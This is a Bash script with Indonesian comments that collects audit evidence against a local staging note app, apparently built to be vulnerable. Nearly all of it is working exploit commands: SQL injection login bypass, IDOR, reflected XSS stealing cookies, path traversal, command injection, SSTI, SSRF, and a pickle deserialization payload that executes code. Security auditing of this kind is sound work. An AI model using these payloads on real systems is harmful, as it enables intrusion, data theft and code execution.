#!/usr/bin/env bash
# Mengumpulkan bukti eksploitasi manual terhadap CatatanKu (staging).
# Prasyarat: aplikasi berjalan di http://127.0.0.1:5000
set -uo pipefail
BASE=${BASE:-http://127.0.0.1:5000}
OUT=${OUT:-docs/audit/evidence}
COOKIE=$(mktemp)
mkdir -p "$OUT"
rm -f "$COOKIE"

section() { echo "===== $1 =====" ; }

{
  section "1. SQL Injection - login bypass"
  curl -s -c "$COOKIE" -o /dev/null -w "HTTP %{http_code} -> Location: %{redirect_url}\n" \
    -d "username=admin' -- &password=x" "$BASE/login"
} > "$OUT/01_sqli_login.txt"

{
  section "2. IDOR - budi membaca catatan privat admin (id=1)"
  rm -f "$COOKIE"
  curl -s -c "$COOKIE" -o /dev/null -d "username=budi&password=password123" "$BASE/login"
  curl -s -b "$COOKIE" "$BASE/note/1" | grep -A2 -B2 "Sup3rS3cret" | sed 's/^[[:space:]]*//'
} > "$OUT/02_idor.txt"

{
  section "3. Reflected XSS pada parameter pencarian"
  curl -s -b "$COOKIE" "$BASE/notes?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E" \
    | grep -o "<script>alert(document.cookie)</script>" | head -1
} > "$OUT/03_xss_reflected.txt"

{
  section "4. Path Traversal pada endpoint download"
  curl -s "$BASE/download?file=../../requirements.txt"
} > "$OUT/04_path_traversal.txt"

{
  section "5. OS Command Injection pada panel admin"
  curl -s "$BASE/admin?dir=static%3Bid" | grep -a -o "uid=[^< ]*" | head -1
} > "$OUT/05_command_injection.txt"

{
  section "6. Server Side Template Injection (SSTI)"
  curl -s "$BASE/tools/greet?name=%7B%7B7*7%7D%7D"
} > "$OUT/06_ssti.txt"

{
  section "7. SSRF - server mengakses endpoint internal"
  curl -s "$BASE/tools/fetch?url=http://127.0.0.1:5000/api/users" | head -c 300
} > "$OUT/07_ssrf.txt"

{
  section "8. Insecure Deserialization (pickle) -> RCE"
  PAYLOAD=$(python3 -c 'import base64,pickle,subprocess; print(base64.b64encode(pickle.dumps(type("E",(object,),{"__reduce__":lambda s:(subprocess.check_output,(["id"],))})())).decode())')
  curl -s -d "payload=$PAYLOAD" "$BASE/tools/import" | head -c 300
} > "$OUT/08_deserialization.txt"

{
  section "9. Data user & hash password tanpa autentikasi"
  curl -s "$BASE/api/users" | head -c 600
} > "$OUT/09_api_users.txt"

{
  section "10. Panel admin tanpa autentikasi"
  curl -s -o /dev/null -w "GET /admin tanpa login -> HTTP %{http_code}\n" "$BASE/admin"
} > "$OUT/10_unauth_admin.txt"

rm -f "$COOKIE"
echo "Bukti tersimpan di $OUT:"
ls -1 "$OUT"
